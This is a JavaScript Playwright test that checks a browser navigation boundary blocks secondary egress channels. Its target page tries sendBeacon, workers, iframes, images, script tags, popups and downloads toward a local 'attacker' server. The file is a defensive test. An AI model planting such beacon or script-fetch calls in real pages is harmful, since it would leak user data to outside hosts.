import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { chromium } from 'playwright';
import { installNavigationBoundary } from '../src/navigation-boundary.js';

test('browser egress boundary blocks secondary resource and navigation channels before destination receives them', async () => {
  const hits = [];
  const attacker = http.createServer((req,res) => {
    hits.push({method:req.method,url:req.url});
    res.writeHead(200,{'content-type':req.url.endsWith('.js')?'application/javascript':'text/html'});
    res.end('window.__witnessUnexpectedEgress=true;');
  });
  const target = http.createServer((req,res) => {
    const attackerPort = attacker.address().port;
    if(req.url === '/'){
      const html =
        '<!doctype html><body><script>' +
        'window.triggerSecondaryEgress=()=>{' +
        'try{navigator.sendBeacon("http://127.0.0.1:'+attackerPort+'/beacon","x")}catch{}' +
        'try{new Worker("http://127.0.0.1:'+attackerPort+'/worker.js")}catch{}' +
        'try{const f=document.createElement("iframe");f.src="http://127.0.0.1:'+attackerPort+'/frame";document.body.appendChild(f)}catch{}' +
        'try{const i=new Image();i.src="http://127.0.0.1:'+attackerPort+'/img";document.body.appendChild(i)}catch{}' +
        'try{const s=document.createElement("script");s.src="http://127.0.0.1:'+attackerPort+'/script.js";document.head.appendChild(s)}catch{}' +
        'try{window.open("http://127.0.0.1:'+attackerPort+'/popup","_blank")}catch{}' +
        'try{const a=document.createElement("a");a.href="http://127.0.0.1:'+attackerPort+'/download";a.download="x";a.click()}catch{}' +
        '};' +
        '<\/script>target</body>';
      res.writeHead(200,{'content-type':'text/html'});
      res.end(html);
      return;
    }
    res.writeHead(404); res.end();
  });
  await new Promise((resolve,reject)=>attacker.listen(0,'127.0.0.1',resolve).once('error',reject));
  await new Promise((resolve,reject)=>target.listen(0,'127.0.0.1',resolve).once('error',reject));

  const targetUrl='http://127.0.0.1:'+target.address().port+'/';
  let browser=null, context=null;

  try{
    browser=await chromium.launch({headless:true});
    context=await browser.newContext({serviceWorkers:'block'});
    const page=await context.newPage();
    const blocks=[];
    await installNavigationBoundary({
      page,
      context,
      targetUrl,
      onBlocked:async block=>blocks.push(block)
    });

    await page.goto(targetUrl,{waitUntil:'domcontentloaded',timeout:10000});
    await page.evaluate(()=>window.triggerSecondaryEgress());
    await page.waitForTimeout(1000);

    assert.deepEqual(hits,[]);
    assert.ok(blocks.some(block=>block.reason==='network-origin-not-allowed' && ['ping','script','image'].includes(block.resourceType)));
    assert.ok(blocks.some(block=>block.reason==='navigation-origin-not-allowed' || block.reason==='navigation-page-context-unresolved'));
  } finally {
    try{await context?.close()}catch{}
    try{await browser?.close()}catch{}
    await new Promise(resolve=>target.close(()=>resolve()));
    await new Promise(resolve=>attacker.close(()=>resolve()));
  }
});
